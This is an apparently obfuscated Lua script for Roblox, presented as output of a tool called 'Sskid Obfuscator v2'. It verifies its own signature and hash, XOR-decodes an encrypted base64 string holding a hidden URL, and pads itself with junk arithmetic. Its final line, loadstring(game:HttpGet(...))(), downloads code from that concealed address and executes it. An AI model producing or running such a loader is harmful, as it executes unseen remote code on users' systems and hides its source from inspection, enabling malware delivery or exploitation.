-- ═══════════════════════════════════════════════════
-- Sskid Obfuscator v2 (final)
-- SIG: eauhgZ1KT0wDv7AgA8vonJtphlOxj57O
-- HASH: 1410968954
-- ⚠ Header must be intact; script verifies itself
-- ═══════════════════════════════════════════════════
--<<SKV2_START>>

local _SIG_53b7 = "eauhgZ1KT0wDv7AgA8vonJtphlOxj57O"
local _OK_53b7 = false
local _FAILED_53b7 = false

local function _bxor_53b7(a, b)
    local r, bit = 0, 1
    while a > 0 or b > 0 do
        local aa, bb = a % 2, b % 2
        if aa ~= bb then r = r + bit end
        a = math.floor(a / 2); b = math.floor(b / 2); bit = bit * 2
    end
    return r
end

local function _hash_53b7(s)
    local h = 0
    for i = 1, #s do h = (h * 31 + s:byte(i)) % 2147483647 end
    return h
end

local function _read_self_53b7()
    local ok, info = pcall(debug.getinfo, 1, "S")
    if not ok or not info or not info.source then return nil end
    local s = info.source
    if s:sub(1,1) ~= "@" then return nil end
    local path = s:sub(2)
    if not path or path == "" then return nil end
    if readfile then
        local ok2, c = pcall(readfile, path)
        if ok2 and c and #c > 0 then return c end
    end
    if io and io.open then
        local ok3, f = pcall(io.open, path, "r")
        if ok3 and f then
            local c = f:read("*a"); f:close()
            if c and #c > 0 then return c end
        end
    end
    return nil
end

local function _verify_53b7()
    local src = _read_self_53b7()
    if not src then
        _OK_53b7 = true
        return true
    end
    src = src:gsub("\r\n", "\n"):gsub("\r", "\n")
    local hdr_sig = src:match("SIG:%s*([%w]+)")
    if hdr_sig ~= _SIG_53b7 then _FAILED_53b7 = true; return false end
    local hdr_hash = src:match("HASH:%s*(%d+)")
    if not hdr_hash then _FAILED_53b7 = true; return false end
    local region = src:match("%-%-<<SKV2_START>>\n(.-)\n%-%-<<SKV2_END>>")
    if not region then _FAILED_53b7 = true; return false end
    if tostring(_hash_53b7(region)) ~= hdr_hash then _FAILED_53b7 = true; return false end
    _OK_53b7 = true
    return true
end

local function _derive_53b7(sig)
    local k1, k2, k3 = {}, {}, {}
    local acc = 0
    for i = 1, #sig do
        acc = (acc * 31 + sig:byte(i)) % 4294967296
        k1[i] = acc % 256
    end
    local idx = #sig + 1
    while idx <= 16 do
        acc = (acc * 31 + ((idx - 1) * 7)) % 4294967296
        k1[idx] = acc % 256; idx = idx + 1
    end
    local acc2 = 305419896
    for i = 1, #sig do
        acc2 = (acc2 * 17 + sig:byte(i) + 42) % 4294967296
        k2[i] = acc2 % 256
    end
    idx = #sig + 1
    while idx <= 16 do
        acc2 = (acc2 * 17 + (idx - 1)) % 4294967296
        k2[idx] = acc2 % 256; idx = idx + 1
    end
    for i = 1, 16 do k3[i] = _bxor_53b7(k1[i], k2[i]) end
    return k1, k2, k3
end

local _K1_53b7, _K2_53b7, _K3_53b7 = _derive_53b7(_SIG_53b7)
local _cache_53b7 = {}
local _b64_53b7 = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
local _b64map_53b7 = {}
for i = 1, #_b64_53b7 do _b64map_53b7[_b64_53b7:sub(i,i)] = i - 1 end

local _ENC_53b7 = {}

local function _S_53b7(n)
    if _FAILED_53b7 then return "" end
    if _cache_53b7[n] then return _cache_53b7[n] end
    local enc = _ENC_53b7[n]
    if not enc then return "" end
    local raw = {}; local acc, cnt = 0, 0
    for j = 1, #enc do
        local c = enc:sub(j,j)
        if c == "=" then break end
        local v = _b64map_53b7[c]
        if v then
            acc = acc + v * (64 ^ (3 - cnt)); cnt = cnt + 1
            if cnt == 4 then
                cnt = 0
                raw[#raw+1] = math.floor(acc/65536) % 256
                raw[#raw+1] = math.floor(acc/256) % 256
                raw[#raw+1] = acc % 256
                acc = 0
            end
        end
    end
    if cnt == 2 then raw[#raw+1] = math.floor(acc/65536) % 256
    elseif cnt == 3 then
        raw[#raw+1] = math.floor(acc/65536) % 256
        raw[#raw+1] = math.floor(acc/256) % 256
    end
    local n2 = #raw
    for i = 1, n2 do
        raw[i] = _bxor_53b7(raw[i], (i - 1) % 256 + 1)
        raw[i] = _bxor_53b7(raw[i], _K3_53b7[((i - 1) % 16) + 1])
    end
    for i = 1, n2 do
        raw[i] = _bxor_53b7(raw[i], _K2_53b7[((i - 1) % 16) + 1])
    end
    for i = 1, n2 do
        raw[i] = _bxor_53b7(raw[i], _K1_53b7[((i - 1) % 16) + 1])
    end
    local s = ""
    for i = 1, n2 do s = s .. string.char(raw[i]) end
    _cache_53b7[n] = s
    return s
end

if not _verify_53b7() then
    error("Sskid v2: integrity check failed", 0)
end
_ENC_53b7 = {"aXZ3dHY8KCd7a3wiamd7eGRwZmdwZHR3d25+cmkwfE9MDUlFSEsRHhgcGgFOQUNcUFAcd2x0cmoMDX1dT1Ngbi03Ims3IyE7ZiIuLSk9YD0wOz17Fi81PSt/aWxoaRkBEw9NCBAH"}
do local _d4716=388+7923; local _d9917=_d4716*3-388; if _d9917>99999999 then _d9917=0 end end
do local _d2689=704+4418; local _d3532=_d2689*3-704; if _d3532>99999999 then _d3532=0 end end
do local _d2755=508+5485; local _d2338=_d2755*3-508; if _d2338>99999999 then _d2338=0 end end
loadstring(game:HttpGet(_S_53b7(1)))()
--<<SKV2_END>>
